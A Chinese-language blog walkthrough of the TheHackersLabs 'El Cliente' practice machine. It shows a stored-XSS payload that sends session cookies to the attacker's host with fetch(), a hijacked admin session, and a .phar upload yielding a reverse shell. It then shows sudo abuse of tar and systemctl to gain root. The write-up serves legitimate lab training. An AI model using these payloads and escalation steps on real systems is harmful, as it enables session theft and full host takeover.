---
date: 2024-12-17T18:21:00+08:00
title : 'TheHackLabs-El Cliente'
categories:
  - Target Machine
tags:
  - thehackerslabs
---

```text
$ nmap -sT -sVC -O 192.168.1.67 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 16:91:39:66:59:eb:2f:c5:65:3c:9a:41:31:1a:f3:37 (ECDSA)
|_  256 a7:87:77:81:bd:ce:b2:7b:78:a6:39:00:8b:03:91:16 (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-title: Arka Construcciones
|_http-server-header: Apache/2.4.58 (Ubuntu)
MAC Address: 08:00:27:AD:9C:DA (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl http://192.168.1.67/
...
            <li><a href="http://arka.thl/index.php">Home</a></li>
            <li><a href="http://arka.thl/about-us.php">Acerca De</a></li>
            <li><a href="http://arka.thl/contact.php">Contactar</a></li>
...

$ echo "192.168.1.67   arka.thl" | sudo tee -a /etc/hosts
192.168.1.67  arka.thl

$ gobuster dir -u http://arka.thl/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x html,php,txt,zip
/index.php            (Status: 200) [Size: 9407]
/images               (Status: 301) [Size: 305] [--> http://arka.thl/images/]
/contact.php          (Status: 200) [Size: 4939]
/assets               (Status: 301) [Size: 305] [--> http://arka.thl/assets/]
/db.php               (Status: 200) [Size: 0]
/README.txt           (Status: 200) [Size: 1344]
/javascript           (Status: 301) [Size: 309] [--> http://arka.thl/javascript/]
/about-us.php         (Status: 200) [Size: 2982]
/config.php           (Status: 200) [Size: 0]
/process.php          (Status: 200) [Size: 0]
/views                (Status: 301) [Size: 304] [--> http://arka.thl/views/]
/LICENSE.txt          (Status: 200) [Size: 17128]
```

我们看到有一个 /contact.php

我们在  /contact.php 里面发第一个包

这里我们看到有个留言板之类的东西，我们可以尝试一下 XSS

![截图 1](assets/001.png)

![截图 2](assets/002.png)

翻译一下

名称是强制性的，不得超过50个字符，只能包含字母和空格。

姓氏是强制性的，不得超过50个字符，只能包含字母和空格。

电话号码是强制性的，必须包含8至15个数字，并且可以在开头包含“+”。

![截图 3](assets/003.png)

HttpOnly 的设置问题：

```text
XSS payload: <img src=x onerror="fetch('http://192.168.1.32/?c='+document.cookie);this.onerror=null;">
$ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.1.67 - - [08/Feb/2025 23:22:07] "GET /?c=PHPSESSID=td0aft2q4nu7edggqhtats1gt5 HTTP/1.1" 200 -
...
```

img标签会尝试加载src=x(失败)

触发onerror事件

onerror中又设置了新的src

新的src又会触发一次网络请求

这个过程可能因为页面加载时机不同而执行多次

```text
$ wfuzz --hh 9342 -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u 'arka.thl' -H 'Host: FUZZ.arka.thl'
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000024:   302        0 L      0 W        0 Ch        "admin"
000000290:   302        0 L      0 W        0 Ch        "www.admin"
```

把这个添加到 hosts 文件里面

```text
$ sudo vim /etc/hosts
192.168.1.31  arka.thl admin.arka.thl

$ gobuster dir -u http://admin.arka.thl/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x html,php,txt
/index.php            (Status: 302) [Size: 0] [--> login.php]
/img                  (Status: 301) [Size: 314] [--> http://admin.arka.thl/img/]
/login.php            (Status: 200) [Size: 3218]
/projects.php         (Status: 302) [Size: 0] [--> login.php]
/uploads              (Status: 301) [Size: 318] [--> http://admin.arka.thl/uploads/]
/css                  (Status: 301) [Size: 314] [--> http://admin.arka.thl/css/]
/db.php               (Status: 200) [Size: 0]
/js                   (Status: 301) [Size: 313] [--> http://admin.arka.thl/js/]
/javascript           (Status: 301) [Size: 321] [--> http://admin.arka.thl/javascript/]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/vendor               (Status: 301) [Size: 317] [--> http://admin.arka.thl/vendor/]
/config.php           (Status: 200) [Size: 0]
/utils.php            (Status: 200) [Size: 0]
/LICENSE              (Status: 200) [Size: 1091]
/validate.php         (Status: 200) [Size: 0]

$ cat /etc/hosts
192.168.1.67    arka.thl admin.arka.thl
127.0.0.1       localhost
127.0.1.1       kali

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

使用 BurpSuite 抓包之后访问 http://admin.arka.thl 添加以下的 header

```text
Cookie: PHPSESSID=n13kcj23mlepr6dto3supottfv
```

或者直接在浏览器里面 F12 添加一个 Cookie 也行

成功进入

可以在这里上传文件

```text
TIPS:
```

项目名称是强制性的，不得超过80个字符，只能包含字母和空格。

客户名称是强制性的，不得超过80个字符，只能包含字母和空格。

不允许的文件类型。只接受.pdf、.doc和.odt文件。

```text
$ gobuster dir -u http://admin.arka.thl/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip
/index.php            (Status: 302) [Size: 0] [--> login.php]
/img                  (Status: 301) [Size: 314] [--> http://admin.arka.thl/img/]
/login.php            (Status: 200) [Size: 3218]
/projects.php         (Status: 302) [Size: 0] [--> login.php]
/uploads              (Status: 301) [Size: 318] [--> http://admin.arka.thl/uploads/]
/css                  (Status: 301) [Size: 314] [--> http://admin.arka.thl/css/]
/db.php               (Status: 200) [Size: 0]
/js                   (Status: 301) [Size: 313] [--> http://admin.arka.thl/js/]
/javascript           (Status: 301) [Size: 321] [--> http://admin.arka.thl/javascript/]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/vendor               (Status: 301) [Size: 317] [--> http://admin.arka.thl/vendor/]
/config.php           (Status: 200) [Size: 0]
/utils.php            (Status: 200) [Size: 0]
/LICENSE              (Status: 200) [Size: 1091]
/validate.php         (Status: 200) [Size: 0]
```

发现允许传 .phar

```text
$ curl http://admin.arka.thl/uploads/67a8358942075_1.phar
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.67] 45660
Linux TheHackersLabs-ElCliente 6.8.0-50-generic #51-Ubuntu SMP PREEMPT_DYNAMIC Sat Nov  9 17:58:29 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
 04:58:12 up 53 min,  0 user,  load average: 8.27, 8.11, 4.49
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU  WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$
```

先说 bug

```text
bash-5.2$ ls -l /bin/bash
-rwsr-xr-x 1 root root 1446024 Mar 31  2024 /bin/bash
bash-5.2# id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
```

就 ok 了，然后我们正常解法

```text
bash-5.2$ cat /var/www/html/admin.arka.thl/db.php
<?php
const DB_HOST = '127.0.0.1';
const DB_USER = 'scott';
const DB_PASSWORD = 'gp34cb$ka64tfp10!';
const DB_NAME = 'arka_db';

$mysqli = new mysqli(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME);

if (mysqli_error($mysqli)) {
  die('Ocurrio un error al conectarse a la base de datos ' . mysqli_error($mysqli));
}

bash-5.2$ su scott
Password: gp34cb$ka64tfp10!
bash-5.2$ id
uid=1001(scott) gid=1001(scott) groups=1001(scott),100(users)

bash-5.2$ sudo -l
[sudo] password for scott:
Matching Defaults entries for scott on TheHackersLabs-ElCliente:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User scott may run the following commands on TheHackersLabs-ElCliente:
    (kobe) PASSWD: /usr/bin/tar

bash-5.2$ sudo -u kobe tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
$ id
uid=1000(kobe) gid=1000(kobe) groups=1000(kobe)
$ bash
bash-5.2$ sudo -l
Matching Defaults entries for kobe on TheHackersLabs-ElCliente:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User kobe may run the following commands on TheHackersLabs-ElCliente:
    (ALL) NOPASSWD: /bin/systemctl
```

不要在 /tmp 目录下面操作，因为 linux 不允许在 /tmp 下面去做 service 操作

```text
bash-5.2$ echo '[Service]' > /home/kobe/exp.service
bash-5.2$ echo 'Type=oneshot' >> /home/kobe/exp.service
bash-5.2$ echo 'ExecStart=/bin/sh -c "chmod u+s /bin/bash' >> /home/kobe/exp.service
bash-5.2$ echo '[Install]' >> /home/kobe/exp.service
bash-5.2$ sudo systemctl link /home/kobe/exp.service
Created symlink /etc/systemd/system/exp.service → /home/kobe/exp.service.
bash-5.2$ sudo systemctl enable --now /home/kobe/exp.service
Created symlink /etc/systemd/system/multi-user.target.wants/exp.service → /home/kobe/exp.service.

bash-5.2$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1446024 Mar 31  2024 /bin/bash

bash-5.2$ bash -p
bash-5.2# id
uid=1000(kobe) gid=1000(kobe) euid=0(root) groups=1000(kobe)

bash-5.2# cat user.txt
12595a7851c25233e157884a46331355
bash-5.2# cat /root/root.txt
526c3069f7a4d21d9e2dfb65ba1240c7
```

原页链接（显示文字与地址不同）

```text
http://www.admin
```
